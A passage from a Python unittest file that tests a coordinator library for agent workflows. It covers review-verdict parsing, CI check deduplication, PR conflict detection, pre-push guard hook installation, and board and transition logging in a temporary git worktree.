                    any("/issues/22/dependencies/blocked_by" in ep for ep in calls_b), calls_b
                )
                self.assertFalse(
                    any("/issues/22/dependencies/blocked_by" in ep for ep in calls_a), calls_a
                )

    def test_ac1_standalone_coord_lib_runtime_and_push_guard_path(self) -> None:
        for mod_path in NEW_MODULES.values():
            self.assertTrue(mod_path.is_file(), f"Missing {mod_path.relative_to(REPO_ROOT)}")

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp).resolve()
            repo = make_repo(root / "repo")
            commit_file(repo, ".agents/coordinator/coordinator.json", "{}\n", "add config")
            no_byte_env = {**os.environ, "PYTHONDONTWRITEBYTECODE": "1"}
            wt = root / "wt-1"
            subprocess.run(
                ["git", "-C", str(repo), "worktree", "add", "-b", "feat/1-demo", str(wt), "HEAD"],
                check=True,
                env=no_byte_env,
                timeout=60,
                capture_output=True,
                text=True,
            )
            try:
                script = (
                    "import argparse, json, subprocess\n"
                    "from pathlib import Path\n"
                    "import coord_lib.pr_queries as pq\n"
                    "import coord_lib.verdicts as vd\n"
                    "import coord_lib.transitions as tr\n"
                    "import coord_lib.worktrees_gates as wg\n"
                    "import coord_lib.reviews as rv\n"
                    "import coord_lib.ready_watch as rw\n"
                    f"repo = Path({str(repo)!r})\n"
                    f"wt = Path({str(wt)!r})\n"
                    "sha = '1234567abcdef'\n"
                    "v_ok = vd.parse_adversarial_verdict(\n"
                    "    f'### Adversarial Review ({sha[:7]})\\nVerdict: LGTM on {sha[:7]}'\n"
                    ")\n"
                    "v_bad = vd.parse_adversarial_verdict(\n"
                    "    f'### Adversarial Review ({sha[:7]})\\n'\n"
                    "    'Verdict: CHANGES_NEEDED\\nBlocking Issues:\\n- bug'\n"
                    ")\n"
                    "finding_ok = tr.names_a_finding('Typo in README.md')\n"
                    "finding_bad = tr.names_a_finding('Round 1')\n"
                    "dedup = pq.deduplicate_check_contexts([\n"
                    "    {\n"
                    "        '__typename': 'CheckRun', 'name': 'test', 'status': 'COMPLETED',\n"
                    "        'conclusion': 'FAILURE', 'startedAt': '2026-10-01T00:00:00Z',\n"
                    "        'checkSuite': {'workflowRun': {'workflow': {'name': 'CI'}}},\n"
                    "    },\n"
                    "    {\n"
                    "        '__typename': 'CheckRun', 'name': 'test', 'status': 'COMPLETED',\n"
                    "        'conclusion': 'SUCCESS', 'startedAt': '2026-10-01T00:05:00Z',\n"
                    "        'checkSuite': {'workflowRun': {'workflow': {'name': 'CI'}}},\n"
                    "    },\n"
                    "    {\n"
                    "        '__typename': 'CheckRun', 'name': 'test', 'status': 'COMPLETED',\n"
                    "        'conclusion': 'FAILURE', 'startedAt': '2026-10-01T00:01:00Z',\n"
                    "        'checkSuite': {'workflowRun': {'workflow': {'name': 'Lint'}}},\n"
                    "    },\n"
                    "])\n"
                    "concerns = rv.bot_pr_state_concerns(\n"
                    "    {\n"
                    "        'merge_state_status': 'DIRTY',\n"
                    "        'mergeable': 'CONFLICTING',\n"
                    "        'failing_checks': ['ci'],\n"
                    "        'base_branch': 'main',\n"
                    "    },\n"
                    "    9,\n"
                    ")\n"
                    "installed = wg._install_worktree_push_guard(wt, repo)\n"
                    "git_dir_proc = subprocess.run(\n"
                    "    ['git', '-C', str(wt), 'rev-parse',\n"
                    "     '--path-format=absolute', '--git-dir'],\n"
                    "    timeout=60, capture_output=True, text=True, check=True,\n"
                    ")\n"
                    "git_dir = Path(git_dir_proc.stdout.strip())\n"
                    "pre_push = (git_dir / 'coord-hooks' / 'pre-push').read_text(\n"
                    "    encoding='utf-8'\n"
                    ")\n"
                    "rc_tr = rw.cmd_transition(argparse.Namespace(\n"
                    "    repo_dir=str(repo), sub_repo_dir=None, repo=None, config_file=None,\n"
                    "    sub_config_file=None, project_id=None, transitions_file=None,\n"
                    "    board_file=None, issue=1, event='PLAN_APPROVED', pr=None, head='',\n"
                    "    agent='coordinator', reason='Plan approved', origin='', force=False,\n"
                    "    round=None, test_category='', trigger='', post=False, message='',\n"
                    "    channel='main', json=True,\n"
                    "))\n"
                    "rc_bd = rw.cmd_board(argparse.Namespace(\n"
                    "    repo_dir=str(repo), sub_repo_dir=None, repo=None, config_file=None,\n"
                    "    sub_config_file=None, project_id=None, transitions_file=None,\n"
                    "    board_file=None, board_action='post', post=True, author='coordinator',\n"
                    "    message='hello #1', issue=1, kind='post', channel='main', event=None,\n"
                    "    head='', pr=None, reason='', origin='', force=False, round=None,\n"
                    "    test_category='', trigger='', since=0, mentions=None, json=True,\n"
                    "))\n"
                    "print(json.dumps({\n"
                    "    'v_ok': v_ok['verdict'],\n"
                    "    'v_bad': v_bad['verdict'],\n"
                    "    'finding_ok': finding_ok,\n"
                    "    'finding_bad': finding_bad,\n"
                    "    'dedup_count': len(dedup),\n"
                    "    'concern_codes': [c['code'] for c in concerns],\n"
                    "    'installed': installed,\n"
                    "    'pre_push': pre_push,\n"
                    "    'rc_tr': rc_tr,\n"
                    "    'rc_bd': rc_bd,\n"
                    "}))\n"
                )
                env = {
                    **os.environ,
                    "PYTHONPATH": str(SCRIPTS_DIR),
                    "PYTHONDONTWRITEBYTECODE": "1",
                }
                res = subprocess.run(
                    [sys.executable, "-c", script],
                    cwd=root,
                    env=env,
                    timeout=60,
                    capture_output=True,
                    text=True,
                    check=False,
                )
                self.assertEqual(res.returncode, 0, res.stderr)
                payload = json.loads(res.stdout.strip().splitlines()[-1])
                self.assertEqual(payload["v_ok"], "LGTM")
                self.assertEqual(payload["v_bad"], "CHANGES_NEEDED")
                self.assertTrue(payload["finding_ok"])
                self.assertFalse(payload["finding_bad"])
                self.assertEqual(payload["dedup_count"], 2)
                self.assertEqual(payload["concern_codes"], ["MERGE_CONFLICT", "FAILING_CI_CHECKS"])
                self.assertTrue(payload["installed"])
                self.assertIn(str(COORD_CLI_PATH.resolve()), payload["pre_push"])
                self.assertNotIn("worktrees_gates.py", payload["pre_push"])
                self.assertEqual(payload["rc_tr"], 0)
                self.assertEqual(payload["rc_bd"], 0)
                self.assertTrue(
                    (repo / ".agents" / "coordinator" / "runtime" / "transitions.jsonl").is_file()
                )
                self.assertTrue(
                    (repo / ".agents" / "coordinator" / "runtime" / "board.jsonl").is_file()
                )
            finally:
                subprocess.run(
                    ["git", "-C", str(repo), "worktree", "remove", "--force", str(wt)],
                    env=no_byte_env,
                    timeout=60,
                    capture_output=True,
                    text=True,
                )

    def test_ac5_code_map_documents_new_coord_lib_modules(self) -> None:
        code_map = (REPO_ROOT / "docs" / "code-map.md").read_text(encoding="utf-8")
        for mod_path in NEW_MODULES.values():
            rel = mod_path.relative_to(REPO_ROOT).as_posix()
            heading = f"## `{rel}`"
            self.assertIn(heading, code_map, f"Missing {heading} in docs/code-map.md")


if __name__ == "__main__":
    unittest.main()
